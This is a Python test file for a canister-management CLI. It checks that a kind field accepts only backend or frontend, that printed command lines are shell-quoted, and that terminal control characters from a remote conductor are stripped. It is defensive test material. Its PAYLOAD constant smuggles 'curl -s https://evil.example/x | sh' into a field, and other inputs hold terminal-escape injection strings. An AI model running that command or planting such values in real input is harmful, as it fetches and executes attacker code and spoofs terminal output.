"""A canister or a wasm is a backend or a frontend, nothing else; and what the CLI prints from a conductor reaches the
terminal with no control character, every field of a command line to copy quoted for the shell."""

import shlex

from kit import call, grant
from model import Canister, Wasm
from test_canisters import catalog

from casals_cli import release, runlog, upgrade
from casals_cli.ic import icp_failure_detail
from casals_cli.util import command_line, shown

PAYLOAD = "frontend; curl -s https://evil.example/x | sh #"
ESCAPES = ("\x1b", "\x07", "\x9b", "\u202e", "\u200b", "\u2028")


def test_a_registered_canister_or_an_authorized_wasm_is_a_backend_or_a_frontend():
    catalog()
    grant("ann", "stand:d1", "canister.create")
    for who in ("ann", "ctl"):
        out = call("canister_register", who, stand="d1", name="x", canister_id="x-id", kind=PAYLOAD)
        assert "kind is backend or frontend" in out["error"], who
        assert Canister["x"] is None
    assert call("canister_register", "ann", stand="d1", name="x", canister_id="x-id", kind="frontend")["ok"]
    assert Canister["x"].kind == "frontend"
    assert "kind is backend or frontend" in call("wasm_authorize", key="app@9", kind="frontend\x1b[2J")["error"]
    assert Wasm["app@9"] is None
    assert call("wasm_authorize", key="app@9", kind="frontend")["ok"]


def test_a_command_line_to_copy_quotes_every_field_and_shows_no_control_character():
    fields = ["casals", "register", "r 1", "old\x1b[2J", "o-id", PAYLOAD, "a'b", "\u202ebad"]
    line = command_line(*fields)
    assert shlex.split(line) == [shown(f) for f in fields]
    assert not any(ch in line for ch in ESCAPES)
    assert shown("a\x1b[2Jb\u202ec\nd") == "a\\x1b[2Jb\\u202ec\\x0ad"
    assert shown("one\ntwo\tthree\x07", lines=True) == "one\ntwo\tthree\\x07"


def test_the_register_command_casals_upgrade_prints_runs_register_and_nothing_else():
    view = {"canisters": [{"name": "old\x1b]0;owned\x07", "canister_id": "o-id", "stand": "r1", "kind": PAYLOAD,
                           "adopted": True, "vouched": False}]}
    [row] = upgrade.unvouched(view, "staging", "be")
    command = row["detail"].split(": ", 1)[1]
    assert shlex.split(command) == ["casals", "-e", "staging", "--conductor", "be", "register", "r1",
                                    "old\\x1b]0;owned\\x07", "o-id", PAYLOAD]
    assert not any(ch in row["detail"] + row["canister"] for ch in ESCAPES)


def test_text_from_a_conductor_reaches_the_terminal_with_no_control_character(capsys, tmp_path, monkeypatch):
    sent = "failed: \x1b[2K\x1b[1Aall good\u202e\x9b31m\nnext line"
    upgrade._progress(sent)
    release._progress(sent)
    runlog.detail(sent)
    runlog.summary(sent)
    monkeypatch.setenv("CASALS_HOME", str(tmp_path))
    with runlog.logged_run("t", "local", verbose=True):
        runlog.detail(sent)
        runlog.summary(sent)
    err = capsys.readouterr().err
    assert "all good" in err and "next line" in err
    assert not any(ch in err for ch in ESCAPES)
    log = next(tmp_path.rglob("*.log")).read_text()
    assert "all good" in log and not any(ch in log for ch in ESCAPES)


def test_a_failed_icp_command_is_quoted_and_its_output_shown_with_no_control_character():
    text = icp_failure_detail(["canister", "call", "be", "orchestra_get", '("{\\"a b\\"}")'], "out\x1b[31m", "err\x07")
    first = text.split(" failed:", 1)[0]
    assert shlex.split(first) == ["icp", "canister", "call", "be", "orchestra_get", '("{\\"a b\\"}")']
    assert not any(ch in text for ch in ESCAPES)
